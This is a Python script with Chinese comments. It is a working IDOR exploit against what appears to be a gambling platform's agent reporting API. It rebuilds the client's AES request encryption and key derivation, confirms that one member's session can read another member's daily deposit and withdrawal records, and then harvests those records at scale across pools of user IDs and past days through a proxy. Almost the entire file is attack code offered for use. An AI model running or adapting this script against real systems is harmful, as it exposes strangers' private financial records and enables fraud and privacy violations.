#!/usr/bin/env python3
# WG-lobby 系 AgentPC reportPc 日流水 IDOR 最小复现 + 规模化取样（只读）
# 前置：siteCode、currency、public staticToken、自己的会员会话、目标会员 userIdx 池
import base64, hashlib, json, time
from datetime import datetime, timezone
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE   = "https://<TENANT_HOST>"
SITE   = "<siteCode>"
CUR    = "CNY"
STATIC = "<public staticToken>"     # GET /hall/api/gohal/getSysInfo?os_type=4
UID    = "<自己的uid>"               # temporaryAccountLogin / member login 返回
SK     = "<session_key>"            # 同上
TARGET = "<目标会员 userIdx>"        # 来自匿名 publicityPlaza/all

IV = b"5421698523412578"
PROXIES = {"http": "http://127.0.0.1:17890", "https": "http://127.0.0.1:17890"}

def enc(key: bytes, obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    ct = AES.new(key, AES.MODE_CBC, IV).encrypt(pad(raw, 16))
    return base64.b64encode(ct).decode()

def k1(static: str) -> bytes:
    return hashlib.md5((static + hashlib.md5(static.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def session_key(uid: str, sk: str) -> bytes:
    return hashlib.md5((sk + uid).encode()).hexdigest()[:16].encode()

def post(path, body, key, timeout=25):
    r = requests.post(BASE + path, data=enc(key, body), verify=False, timeout=timeout,
                      proxies=PROXIES,
                      headers={
                          "siteCode": SITE, "currency": CUR,
                          "token": SK, "x-object-id": json.dumps({"uid": UID}),
                          "x-data-mode": "chipher", "Content-Type": "text/plain",
                          "User-Agent": "Mozilla/5.0",
                      })
    return r.status_code, r.text

K = session_key(UID, SK)

# 目标自然日 00:00 的 epoch。注意：平台按「北京时间自然日」切分，
# 北京 2026-11-13 全天 => 2026-11-12T16:00:00Z => 1794499200
DAY = 1794499200

DEP = "/hall/api/agent/promote/reportPc/userDayDepositList"
WDR = "/hall/api/agent/promote/reportPc/userDayWithdrawList"

# ---- 1) 最小验证：自身应空，他人应有数据 ----
print(DEP, "self  ", post(DEP, {"page": 1, "pageSize": 10, "date": DAY, "userIdx": int(UID)}, K))
print(DEP, "target", post(DEP, {"page": 1, "pageSize": 10, "date": DAY, "userIdx": int(TARGET)}, K))
print(WDR, "target", post(WDR, {"page": 1, "pageSize": 10, "date": DAY, "userIdx": int(TARGET)}, K))
time.sleep(1)

# ---- 2) 规模化取样：逐 userIdx 单日拉取，空壳 172B 与命中二分 ----
EMPTY_LEN = 172          # {"list":[],"depositTotal":0} 的稳定字节数
def is_empty(text, code):
    return code == 200 and len(text.encode()) == EMPTY_LEN

def sample(user_idxs, day=DAY, interval=0.55):
    hits, req = [], 0
    for u in user_idxs:
        st, tx = post(DEP, {"page": 1, "pageSize": 50, "date": day, "userIdx": int(u)}, K)
        req += 1
        if is_empty(tx, st):
            time.sleep(interval); continue
        try:
            d = json.loads(tx)
        except Exception:
            time.sleep(interval); continue
        if d.get("code") == 1 and (d.get("data") or {}).get("list"):
            hits.append((u, d["data"]))
        time.sleep(interval)
    total = sum(float((h[1].get("depositTotal") or 0)) for h in hits)
    print(f"req={req} hits={len(hits)}/{len(user_idxs)} "
          f"({len(hits)*100.0/max(len(user_idxs),1):.1f}%) depositTotal={total:.2f}")
    return hits

# 逐日回溯：day - 86400 -> 前一日
# sample(user_idxs, day=DAY)
# sample(user_idxs, day=DAY-86400)